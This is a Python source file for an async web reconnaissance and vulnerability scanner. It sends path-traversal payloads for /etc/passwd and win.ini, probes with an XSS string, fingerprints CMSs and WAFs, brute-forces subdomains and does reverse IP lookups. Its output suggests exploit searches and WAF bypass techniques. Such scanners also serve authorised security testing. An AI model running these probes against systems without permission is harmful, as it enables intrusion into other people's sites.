import aiohttp
import re
from urllib.parse import urljoin

class AdvancedWebScanner:
    
    async def scan_lfi_rfi(self, url):
        try:
            result = f"📂 **LFI/RFI Scanner**\n\n"
            result += f"Target: `{url}`\n\n"
            
            lfi_payloads = [
                '../etc/passwd',
                '../../etc/passwd',
                '../../../etc/passwd',
                '../../../../etc/passwd',
                '../../../../../etc/passwd',
                '..\\..\\..\\windows\\win.ini',
                '/etc/passwd',
                'C:\\windows\\win.ini',
                '....//....//....//etc/passwd',
                '..%2F..%2F..%2Fetc%2Fpasswd',
                '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd'
            ]
            
            vulnerabilities = []
            
            async with aiohttp.ClientSession() as session:
                for payload in lfi_payloads:
                    test_url = f"{url}?file={payload}"
                    
                    try:
                        async with session.get(test_url, timeout=aiohttp.ClientTimeout(total=10)) as response:
                            content = await response.text()
                            
                            if 'root:' in content or '[extensions]' in content:
                                vulnerabilities.append({
                                    'payload': payload,
                                    'evidence': content[:100]
                                })
                    except:
                        continue
            
            if vulnerabilities:
                result += f"⚠️ **VULNERABLE to LFI!**\n\n"
                result += f"Found {len(vulnerabilities)} working payloads:\n\n"
                for vuln in vulnerabilities[:5]:
                    result += f"• `{vuln['payload']}`\n"
                    result += f"  Evidence: {vuln['evidence'][:50]}...\n\n"
            else:
                result += "✅ No LFI vulnerabilities detected\n"
            
            return result
        
        except Exception as e:
            return f"❌ Error: {str(e)}"
    
    async def detect_cms(self, url):
        try:
            result = f"🔍 **CMS Detection**\n\n"
            result += f"Target: `{url}`\n\n"
            
            cms_signatures = {
                'WordPress': ['/wp-content/', '/wp-includes/', 'wp-json'],
                'Joomla': ['/components/', '/modules/', 'Joomla!'],
                'Drupal': ['/sites/default/', 'Drupal', '/misc/drupal.js'],
                'Magento': ['/skin/frontend/', 'Mage.Cookies', 'Magento'],
                'PrestaShop': ['/modules/', 'prestashop', 'PrestaShop'],
                'OpenCart': ['/catalog/view/', 'OpenCart', 'index.php?route='],
                'vBulletin': ['vbulletin', 'showthread.php', 'forumdisplay.php'],
                'phpBB': ['phpBB', 'viewtopic.php', 'viewforum.php'],
                'Laravel': ['laravel', '_token', 'csrf-token'],
                'Django': ['csrfmiddlewaretoken', '__admin__', 'Django'],
                'SharePoint': ['_layouts/', 'SharePoint', 'SPPageManager']
            }
            
            detected = []
            
            async with aiohttp.ClientSession() as session:
                async with session.get(url, timeout=aiohttp.ClientTimeout(total=10)) as response:
                    content = await response.text()
                    headers = response.headers
                    
                    for cms, signatures in cms_signatures.items():
                        matches = 0
                        for sig in signatures:
                            if sig.lower() in content.lower():
                                matches += 1
                        
                        if 'X-Powered-By' in headers:
                            if cms.lower() in headers['X-Powered-By'].lower():
                                matches += 2
                        
                        if matches >= 1:
                            detected.append({
                                'cms': cms,
                                'confidence': min(matches * 33, 100)
                            })
            
            if detected:
                result += f"✅ **CMS Detected:**\n\n"
                for cms in sorted(detected, key=lambda x: x['confidence'], reverse=True):
                    result += f"• **{cms['cms']}** (Confidence: {cms['confidence']}%)\n"
                
                result += "\n💡 **Next Steps:**\n"
                result += "• Check for known vulnerabilities\n"
                result += "• Look for default admin paths\n"
                result += "• Search for version-specific exploits\n"
            else:
                result += "❌ Could not detect CMS\n"
            
            return result
        
        except Exception as e:
            return f"❌ Error: {str(e)}"
    
    async def find_subdomains(self, domain):
        try:
            result = f"🔍 **Subdomain Finder**\n\n"
            result += f"Domain: `{domain}`\n\n"
            
            common_subs = [
                'www', 'mail', 'ftp', 'admin', 'cpanel', 'webmail',
                'smtp', 'pop', 'ns1', 'ns2', 'test', 'dev',
                'staging', 'api', 'blog', 'shop', 'mobile',
                'vpn', 'remote', 'ssh', 'secure', 'portal',
                'cloud', 'cdn', 'assets', 'static', 'media',
                'images', 'img', 'files', 'download', 'upload',
                'backup', 'old', 'new', 'beta', 'demo'
            ]
            
            found_subdomains = []
            
            import dns.resolver
            
            for sub in common_subs:
                subdomain = f"{sub}.{domain}"
                try:
                    answers = dns.resolver.resolve(subdomain, 'A')
                    if answers:
                        ips = [str(rdata) for rdata in answers]
                        found_subdomains.append({
                            'subdomain': subdomain,
                            'ips': ips
                        })
                except:
                    continue
            
            if found_subdomains:
                result += f"✅ **Found {len(found_subdomains)} Subdomains:**\n\n"
                for sub in found_subdomains[:20]:
                    result += f"• `{sub['subdomain']}`\n"
                    result += f"  IPs: {', '.join(sub['ips'])}\n\n"
                
                if len(found_subdomains) > 20:
                    result += f"... and {len(found_subdomains) - 20} more\n"
            else:
                result += "❌ No subdomains found\n"
            
            return result
        
        except Exception as e:
            return f"❌ Error: {str(e)}"
    
    async def check_waf(self, url):
        try:
            result = f"🛡️ **WAF Detection**\n\n"
            result += f"Target: `{url}`\n\n"
            
            waf_signatures = {
                'Cloudflare': ['cloudflare', 'cf-ray', '__cfduid'],
                'Akamai': ['akamai', 'akamaighost'],
                'AWS WAF': ['x-amzn-', 'aws'],
                'Incapsula': ['incapsula', '_incap_', 'visid_incap'],
                'Sucuri': ['sucuri', 'x-sucuri'],
                'ModSecurity': ['mod_security', 'NOYB'],
                'F5 BIG-IP': ['BigIP', 'F5', 'TS'],
                'Barracuda': ['barra', 'barracuda']
            }
            
            detected_waf = []
            
            async with aiohttp.ClientSession() as session:
                test_url = f"{url}?test=<script>alert(1)</script>"
                
                try:
                    async with session.get(test_url, timeout=aiohttp.ClientTimeout(total=10)) as response:
                        content = await response.text()
                        headers = dict(response.headers)
                        
                        for waf, signatures in waf_signatures.items():
                            for sig in signatures:
                                header_match = any(sig.lower() in str(v).lower() for v in headers.values())
                                content_match = sig.lower() in content.lower()
                                
                                if header_match or content_match:
                                    detected_waf.append(waf)
                                    break
                
                except Exception as e:
                    pass
            
            if detected_waf:
                result += f"⚠️ **WAF Detected:**\n\n"
                for waf in detected_waf:
                    result += f"• {waf}\n"
                
                result += "\n💡 **Bypass Techniques:**\n"
                result += "• Case variation\n"
                result += "• Encoding (URL, Unicode, Hex)\n"
                result += "• HTTP Parameter Pollution\n"
                result += "• Use alternative payloads\n"
            else:
                result += "✅ No WAF detected\n"
            
            return result
        
        except Exception as e:
            return f"❌ Error: {str(e)}"
    
    async def reverse_ip_lookup(self, ip):
        try:
            result = f"🔄 **Reverse IP Lookup**\n\n"
            result += f"IP Address: `{ip}`\n\n"
            
            async with aiohttp.ClientSession() as session:
                url = f"https://api.hackertarget.com/reverseiplookup/?q={ip}"
                
                try:
                    async with session.get(url, timeout=aiohttp.ClientTimeout(total=15)) as response:
                        if response.status == 200:
                            content = await response.text()
                            
                            if 'error' not in content.lower():
                                domains = content.strip().split('\n')
                                
                                result += f"✅ **Found {len(domains)} domains:**\n\n"
                                for domain in domains[:30]:
                                    result += f"• `{domain.strip()}`\n"
                                
                                if len(domains) > 30:
                                    result += f"\n... and {len(domains) - 30} more\n"
                            else:
                                result += "❌ No domains found on this IP\n"
                        else:
                            result += "❌ Lookup failed\n"
                
                except:
                    result += "❌ API unavailable\n"
            
            return result
        
        except Exception as e:
            return f"❌ Error: {str(e)}"
